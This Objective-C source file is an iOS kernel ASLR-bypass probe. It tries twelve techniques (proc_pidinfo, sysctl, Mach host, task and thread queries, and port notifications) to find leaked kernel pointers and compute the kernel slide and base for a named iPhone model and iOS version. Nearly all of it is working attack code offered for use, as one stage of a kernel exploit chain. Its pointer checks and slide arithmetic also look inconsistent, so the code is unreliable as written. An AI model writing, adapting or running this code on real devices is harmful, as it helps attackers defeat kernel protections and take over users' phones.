#import <Foundation/Foundation.h>
#import <os/log.h>
#import <mach/mach.h>
#import <mach/host_info.h>
#import <mach/task_info.h>
#import <mach/thread_info.h>
#import <mach/thread_act.h>
#import <mach/processor_set.h>
#import <mach/processor_info.h>
#import <mach/mach_host.h>
#import <sys/sysctl.h>
#import <unistd.h>

#include "procinfo_leak.h"
#include "crash_guard.h"
#include "sptm_compat.h"

#define PROC_INFO_CALL_PIDINFO      2
#define PROC_PIDTASKINFO_FLAVOR     4
#define PROC_PIDTASKALLINFO_FLAVOR  2
#define PROC_PIDTHREADINFO_FLAVOR   5
#define PROC_PIDLISTFDS_FLAVOR      1
#define PROC_PIDLISTTHREADS_FLAVOR  6

struct _proc_taskinfo {
    uint64_t pti_virtual_size;
    uint64_t pti_resident_size;
    uint64_t pti_total_user;
    uint64_t pti_total_system;
    uint64_t pti_threads_user;
    uint64_t pti_threads_system;
    int32_t  pti_policy;
    int32_t  pti_faults;
    int32_t  pti_pageins;
    int32_t  pti_cow_faults;
    int32_t  pti_messages_sent;
    int32_t  pti_messages_received;
    int32_t  pti_syscalls_mach;
    int32_t  pti_syscalls_unix;
    int32_t  pti_csw;
    int32_t  pti_threadnum;
    int32_t  pti_numrunning;
    int32_t  pti_priority;
};

struct _proc_threadinfo {
    uint64_t pth_user_time;
    uint64_t pth_system_time;
    int32_t  pth_cpu_usage;
    int32_t  pth_policy;
    int32_t  pth_run_state;
    int32_t  pth_flags;
    int32_t  pth_sleep_time;
    int32_t  pth_curpri;
    int32_t  pth_priority;
    int32_t  pth_maxpriority;
    char     pth_name[64];
};

struct _proc_fdinfo {
    int32_t  proc_fd;
    uint32_t proc_fdtype;
};

static int _proc_pidinfo(int pid, int flavor, uint64_t arg,
                         void *buf, int bufsz) {
    return syscall(336, PROC_INFO_CALL_PIDINFO, pid, flavor, arg, buf, bufsz);
}

#define PILOG(r, fmt, ...) do { \
    SPTM_LOG("[KASLR-PI] " fmt, ##__VA_ARGS__); \
    if ((r)->logbuf_len < PI_LEAK_LOG_SIZE - 1) { \
        int _n = snprintf((r)->logbuf + (r)->logbuf_len, \
                          PI_LEAK_LOG_SIZE - (size_t)(r)->logbuf_len, \
                          "[KASLR-PI] " fmt "\n", ##__VA_ARGS__); \
        if (_n > 0) { \
            int _avail = (int)(PI_LEAK_LOG_SIZE - 1 - (size_t)(r)->logbuf_len); \
            (r)->logbuf_len += (_n < _avail) ? _n : _avail; \
        } \
    } \
} while (0)

static bool is_kptr(uint64_t val) {
    if (val == 0 || val == (uint64_t)-1) return false;
    uint16_t top = (val >> 48) & 0xFFFF;
    if (top == 0xFFFF) {
        uint64_t unslid = val & 0x0000FFFFFFFFFFFF;
        return (unslid >= 0xFFFFF00000000ULL && unslid <= 0xFFFFF80000000ULL);
    }
    return false;
}

static uint64_t extract_kslide(uint64_t kptr) {
    uint64_t KERNEL_BASE_UNSLID = 0xFFFFFFF007004000ULL;
    uint64_t masked = kptr & ~0xFFFF000000000000ULL;
    masked |= 0xFFFFF00000000000ULL;
    if (masked < KERNEL_BASE_UNSLID) return 0;
    uint64_t slide = (masked - KERNEL_BASE_UNSLID) & ~0x3FFFULL;
    if (slide > 0x0000000020000000ULL) return 0;
    return slide;
}

static bool try_leak(procinfo_leak_result_t *r, uint64_t val, const char *src) {
    if (!is_kptr(val)) return false;
    uint64_t slide = extract_kslide(val);
    if (slide == 0) return false;
    PILOG(r, "LEAK via %s: ptr=0x%llx slide=0x%llx",
          src, (unsigned long long)val, (unsigned long long)slide);
    r->kaslr_defeated = true;
    r->leaked_ptr = val;
    r->kernel_slide = slide;
    r->kernel_base = 0xFFFFFFF007004000ULL + slide;
    strlcpy(r->source, src, sizeof(r->source));
    return true;
}

static bool scan_buffer(procinfo_leak_result_t *r, const void *buf,
                        size_t len, const char *label) {
    if (len < 8) return false;
    const uint64_t *p = (const uint64_t *)buf;
    size_t count = len / 8;
    for (size_t i = 0; i < count; i++) {
        char tag[96];
        snprintf(tag, sizeof(tag), "%s[%zu]", label, i);
        if (try_leak(r, p[i], tag)) return true;
    }
    return false;
}

static bool probe_pidtaskinfo(procinfo_leak_result_t *r) {
    PILOG(r, "[1/12] proc_pidinfo PIDTASKINFO...");
    r->probes_tried++;
    struct _proc_taskinfo ti = {0};
    int ret = _proc_pidinfo(getpid(), PROC_PIDTASKINFO_FLAVOR, 0, &ti, sizeof(ti));
    if (ret <= 0) { PILOG(r, "  failed (%d errno=%d)", ret, errno); return false; }
    r->probes_with_data++;
    PILOG(r, "  ret=%d vsize=0x%llx rsize=0x%llx", ret,
          (unsigned long long)ti.pti_virtual_size, (unsigned long long)ti.pti_resident_size);
    return scan_buffer(r, &ti, sizeof(ti), "PIDTASKINFO");
}

static bool probe_pidtaskallinfo(procinfo_leak_result_t *r) {
    PILOG(r, "[2/12] proc_pidinfo PIDTASKALLINFO...");
    r->probes_tried++;
    uint8_t buf[1024] = {0};
    int ret = _proc_pidinfo(getpid(), PROC_PIDTASKALLINFO_FLAVOR, 0, buf, sizeof(buf));
    if (ret <= 0) { PILOG(r, "  failed (%d)", ret); return false; }
    r->probes_with_data++;
    PILOG(r, "  ret=%d scanning %d bytes", ret, ret);
    return scan_buffer(r, buf, ret, "PIDTASKALLINFO");
}

static bool probe_pidthreadinfo(procinfo_leak_result_t *r) {
    PILOG(r, "[3/12] proc_pidinfo PIDTHREADINFO...");
    r->probes_tried++;
    thread_act_array_t threads = NULL;
    mach_msg_type_number_t tcnt = 0;
    if (task_threads(mach_task_self(), &threads, &tcnt) != KERN_SUCCESS) return false;
    PILOG(r, "  %u mach threads", tcnt);
    for (mach_msg_type_number_t i = 0; i < tcnt && i < 64; i++) {
        struct _proc_threadinfo thi = {0};
        int tr = _proc_pidinfo(getpid(), PROC_PIDTHREADINFO_FLAVOR,
                               (uint64_t)i, &thi, sizeof(thi));
        if (tr > 0) {
            r->probes_with_data++;
            char label[32];
            snprintf(label, sizeof(label), "THREADINFO.%u", i);
            if (scan_buffer(r, &thi, sizeof(thi), label)) {
                for (mach_msg_type_number_t j = 0; j < tcnt; j++)
                    mach_port_deallocate(mach_task_self(), threads[j]);
                vm_deallocate(mach_task_self(), (vm_address_t)threads, tcnt * sizeof(thread_act_t));
                return true;
            }
        }
        mach_port_deallocate(mach_task_self(), threads[i]);
    }
    vm_deallocate(mach_task_self(), (vm_address_t)threads, tcnt * sizeof(thread_act_t));
    return false;
}

static bool probe_pidlistfds(procinfo_leak_result_t *r) {
    PILOG(r, "[4/12] proc_pidinfo PIDLISTFDS...");
    r->probes_tried++;
    uint8_t buf[4096] = {0};
    int ret = _proc_pidinfo(getpid(), PROC_PIDLISTFDS_FLAVOR, 0, buf, sizeof(buf));
    if (ret <= 0) { PILOG(r, "  failed (%d)", ret); return false; }
    r->probes_with_data++;
    PILOG(r, "  %d fds (%d bytes)", ret / (int)sizeof(struct _proc_fdinfo), ret);
    return scan_buffer(r, buf, ret, "FDINFO");
}

static bool probe_sysctl_proc(procinfo_leak_result_t *r) {
    PILOG(r, "[5/12] sysctl kern.proc.pid...");
    r->probes_tried++;
    int mib[4] = { CTL_KERN, KERN_PROC, KERN_PROC_PID, getpid() };
    struct kinfo_proc kp = {0};
    size_t len = sizeof(kp);
    if (sysctl(mib, 4, &kp, &len, NULL, 0) != 0) {
        PILOG(r, "  sysctl failed: %d", errno); return false;
    }
    r->probes_with_data++;
    PILOG(r, "  kinfo_proc: %zu bytes pid=%d", len, kp.kp_proc.p_pid);
    return scan_buffer(r, &kp, len, "KINFO_PROC");
}

static bool probe_sysctl_allproc(procinfo_leak_result_t *r) {
    PILOG(r, "[6/12] sysctl kern.proc.all...");
    r->probes_tried++;
    int mib[4] = { CTL_KERN, KERN_PROC, KERN_PROC_ALL, 0 };
    size_t len = 0;
    if (sysctl(mib, 3, NULL, &len, NULL, 0) != 0 || len == 0) {
        PILOG(r, "  size query failed"); return false;
    }
    if (len > 2 * 1024 * 1024) len = 2 * 1024 * 1024;
    void *buf = malloc(len);
    if (!buf) return false;
    if (sysctl(mib, 3, buf, &len, NULL, 0) != 0) {
        PILOG(r, "  data failed: %d", errno); free(buf); return false;
    }
    r->probes_with_data++;
    PILOG(r, "  %d procs (%zu bytes)", (int)(len / sizeof(struct kinfo_proc)), len);
    bool found = scan_buffer(r, buf, len, "ALLPROC");
    free(buf);
    return found;
}

static bool probe_host_vm_info(procinfo_leak_result_t *r) {
    PILOG(r, "[7/12] host_info HOST_VM_INFO64...");
    r->probes_tried++;
    vm_statistics64_data_t vmstat = {0};
    mach_msg_type_number_t count = HOST_VM_INFO64_COUNT;
    kern_return_t kr = host_statistics64(mach_host_self(), HOST_VM_INFO64,
                                         (host_info64_t)&vmstat, &count);
    if (kr != KERN_SUCCESS) { PILOG(r, "  failed: 0x%x", kr); return false; }
    r->probes_with_data++;
    PILOG(r, "  count=%u (%zu bytes)", count, count * sizeof(natural_t));
    return scan_buffer(r, &vmstat, count * sizeof(natural_t), "VMINFO64");
}

static bool probe_host_processor_info(procinfo_leak_result_t *r) {
    PILOG(r, "[8/12] host_processor_info...");
    r->probes_tried++;
    natural_t ncpu = 0;
    processor_info_array_t pinfo = NULL;
    mach_msg_type_number_t pinfo_count = 0;
    kern_return_t kr = host_processor_info(mach_host_self(), PROCESSOR_CPU_LOAD_INFO,
                                            &ncpu, &pinfo, &pinfo_count);
    if (kr != KERN_SUCCESS || !pinfo) { PILOG(r, "  failed: 0x%x", kr); return false; }
    r->probes_with_data++;
    size_t total = pinfo_count * sizeof(natural_t);
    PILOG(r, "  %u cpus, %zu bytes", ncpu, total);
    bool found = scan_buffer(r, pinfo, total, "CPU_LOAD");
    vm_deallocate(mach_task_self(), (vm_address_t)pinfo, pinfo_count * sizeof(natural_t));
    return found;
}

static bool probe_processor_set_info(procinfo_leak_result_t *r) {
    PILOG(r, "[9/12] processor_set_info...");
    r->probes_tried++;
    processor_set_name_array_t psets = NULL;
    mach_msg_type_number_t pcnt = 0;
    kern_return_t kr = host_processor_sets(mach_host_self(), &psets, &pcnt);
    if (kr != KERN_SUCCESS || pcnt == 0) { PILOG(r, "  failed: 0x%x", kr); return false; }
    PILOG(r, "  %u processor sets", pcnt);
    for (mach_msg_type_number_t i = 0; i < pcnt; i++) {
        processor_set_basic_info_data_t basic = {0};
        mach_msg_type_number_t cnt = PROCESSOR_SET_BASIC_INFO_COUNT;
        host_t host_out = MACH_PORT_NULL;
        kr = processor_set_info(psets[i], PROCESSOR_SET_BASIC_INFO, &host_out,
                                (processor_set_info_t)&basic, &cnt);
        if (kr == KERN_SUCCESS) {
            r->probes_with_data++;
            if (scan_buffer(r, &basic, sizeof(basic), "PSET_BASIC")) {
                vm_deallocate(mach_task_self(), (vm_address_t)psets, pcnt * sizeof(processor_set_name_t));
                return true;
            }
        }
        processor_set_load_info_data_t load = {0};
        cnt = PROCESSOR_SET_LOAD_INFO_COUNT;
        host_t host_out2 = MACH_PORT_NULL;
        kr = processor_set_info(psets[i], PROCESSOR_SET_LOAD_INFO, &host_out2,
                                (processor_set_info_t)&load, &cnt);
        if (kr == KERN_SUCCESS) {
            r->probes_with_data++;
            if (scan_buffer(r, &load, sizeof(load), "PSET_LOAD")) {
                vm_deallocate(mach_task_self(), (vm_address_t)psets, pcnt * sizeof(processor_set_name_t));
                return true;
            }
        }
    }
    vm_deallocate(mach_task_self(), (vm_address_t)psets, pcnt * sizeof(processor_set_name_t));
    return false;
}

static bool probe_thread_identifier(procinfo_leak_result_t *r) {
    PILOG(r, "[10/12] thread_info THREAD_IDENTIFIER_INFO...");
    r->probes_tried++;
    thread_act_array_t threads = NULL;
    mach_msg_type_number_t tcnt = 0;
    kern_return_t kr = task_threads(mach_task_self(), &threads, &tcnt);
    if (kr != KERN_SUCCESS) { PILOG(r, "  task_threads failed: 0x%x", kr); return false; }
    PILOG(r, "  %u threads", tcnt);
    for (mach_msg_type_number_t i = 0; i < tcnt; i++) {
        thread_identifier_info_data_t ident = {0};
        mach_msg_type_number_t cnt = THREAD_IDENTIFIER_INFO_COUNT;
        kr = thread_info(threads[i], THREAD_IDENTIFIER_INFO, (thread_info_t)&ident, &cnt);
        if (kr == KERN_SUCCESS) {
            r->probes_with_data++;
            PILOG(r, "  thread[%u]: handle=0x%llx id=0x%llx dispatch=0x%llx", i,
                  (unsigned long long)ident.thread_handle,
                  (unsigned long long)ident.thread_id,
                  (unsigned long long)ident.dispatch_qaddr);
            if (try_leak(r, ident.thread_handle, "THREAD.handle") ||
                try_leak(r, ident.thread_id, "THREAD.id") ||
                try_leak(r, ident.dispatch_qaddr, "THREAD.dispatch")) {
                for (mach_msg_type_number_t j = 0; j < tcnt; j++)
                    mach_port_deallocate(mach_task_self(), threads[j]);
                vm_deallocate(mach_task_self(), (vm_address_t)threads, tcnt * sizeof(thread_act_t));
                return true;
            }
        }
        mach_port_deallocate(mach_task_self(), threads[i]);
    }
    vm_deallocate(mach_task_self(), (vm_address_t)threads, tcnt * sizeof(thread_act_t));
    return false;
}

static bool probe_task_vm_info(procinfo_leak_result_t *r) {
    PILOG(r, "[11/12] task_info TASK_VM_INFO...");
    r->probes_tried++;
    task_vm_info_data_t vm = {0};
    mach_msg_type_number_t cnt = TASK_VM_INFO_COUNT;
    kern_return_t kr = task_info(mach_task_self(), TASK_VM_INFO, (task_info_t)&vm, &cnt);
    if (kr != KERN_SUCCESS) { PILOG(r, "  failed: 0x%x", kr); return false; }
    r->probes_with_data++;
    PILOG(r, "  vsize=0x%llx min=0x%llx max=0x%llx",
          (unsigned long long)vm.virtual_size,
          (unsigned long long)vm.min_address,
          (unsigned long long)vm.max_address);
    if (try_leak(r, vm.min_address, "VM.min_address")) return true;
    if (try_leak(r, vm.max_address, "VM.max_address")) return true;
    return scan_buffer(r, &vm, cnt * sizeof(natural_t), "TASK_VM_INFO");
}

static bool probe_port_notification(procinfo_leak_result_t *r) {
    PILOG(r, "[12/12] mach_port dead-name notification...");
    r->probes_tried++;
    mach_port_t port = MACH_PORT_NULL;
    kern_return_t kr = mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &port);
    if (kr != KERN_SUCCESS) return false;
    mach_port_insert_right(mach_task_self(), port, port, MACH_MSG_TYPE_MAKE_SEND);
    mach_port_t notify_port = MACH_PORT_NULL;
    kr = mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &notify_port);
    if (kr != KERN_SUCCESS) { mach_port_deallocate(mach_task_self(), port); return false; }
    mach_port_t prev = MACH_PORT_NULL;
    kr = mach_port_request_notification(mach_task_self(), port, MACH_NOTIFY_DEAD_NAME, 0,
                                        notify_port, MACH_MSG_TYPE_MAKE_SEND_ONCE, &prev);
    if (kr != KERN_SUCCESS) {
        mach_port_deallocate(mach_task_self(), port);
        mach_port_deallocate(mach_task_self(), notify_port);
        return false;
    }
    r->probes_with_data++;
    mach_port_destroy(mach_task_self(), port);
    usleep(10000);
    struct { mach_msg_header_t header; uint8_t payload[512]; } msg = {0};
    msg.header.msgh_size = sizeof(msg);
    msg.header.msgh_local_port = notify_port;
    kr = mach_msg(&msg.header, MACH_RCV_MSG | MACH_RCV_TIMEOUT, 0, sizeof(msg),
                   notify_port, 100, MACH_PORT_NULL);
    if (kr == KERN_SUCCESS) {
        PILOG(r, "  dead-name msg: size=%u id=0x%x", msg.header.msgh_size, msg.header.msgh_id);
        if (scan_buffer(r, &msg, msg.header.msgh_size, "DEAD_NAME_MSG")) {
            mach_port_deallocate(mach_task_self(), notify_port);
            return true;
        }
    }
    mach_port_deallocate(mach_task_self(), notify_port);
    return false;
}

uint64_t kaslr_probe_procinfo(procinfo_leak_result_t *r) {
    memset(r, 0, sizeof(*r));
    PILOG(r, "=== KASLR proc_info/sysctl probe (12 techniques) ===");
    PILOG(r, "target: %s / iOS %s / pid=%d", "iPhone17,2", "27.0.1", getpid());

    struct { const char *name; bool (*fn)(procinfo_leak_result_t *); } pi_probes[] = {
        {"pidtaskinfo",        probe_pidtaskinfo},
        {"pidtaskallinfo",     probe_pidtaskallinfo},
        {"pidthreadinfo",      probe_pidthreadinfo},
        {"pidlistfds",         probe_pidlistfds},
        {"sysctl_proc",        probe_sysctl_proc},
        {"sysctl_allproc",     probe_sysctl_allproc},
        {"host_vm_info",       probe_host_vm_info},
        {"host_processor_info", probe_host_processor_info},
        {"processor_set_info", probe_processor_set_info},
        {"thread_identifier",  probe_thread_identifier},
        {"task_vm_info",       probe_task_vm_info},
        {"port_notification",  probe_port_notification},
    };
    int npi = sizeof(pi_probes) / sizeof(pi_probes[0]);
    for (int i = 0; i < npi; i++) {
        __block bool hit = false;
        const char *pname = pi_probes[i].name;
        bool (*pfn)(procinfo_leak_result_t *) = pi_probes[i].fn;
        guard_result_t gr = guarded_run(pname, 3000, ^{
            hit = pfn(r);
            return hit;
        });
        if (gr.timed_out) {
            PILOG(r, "  %s: TIMEOUT (3s)", pname);
        } else if (gr.crashed) {
            PILOG(r, "  %s: CAUGHT signal %d", pname, gr.signal_caught);
        } else if (hit) {
            goto done;
        }
    }

    PILOG(r, "all 12 probes failed — 0 kernel pointers found");
    PILOG(r, "probes_tried=%d probes_with_data=%d", r->probes_tried, r->probes_with_data);
    return 0;
done:
    PILOG(r, "KASLR DEFEATED: slide=0x%llx base=0x%llx via %s",
          (unsigned long long)r->kernel_slide, (unsigned long long)r->kernel_base, r->source);
    return r->kernel_slide;
}
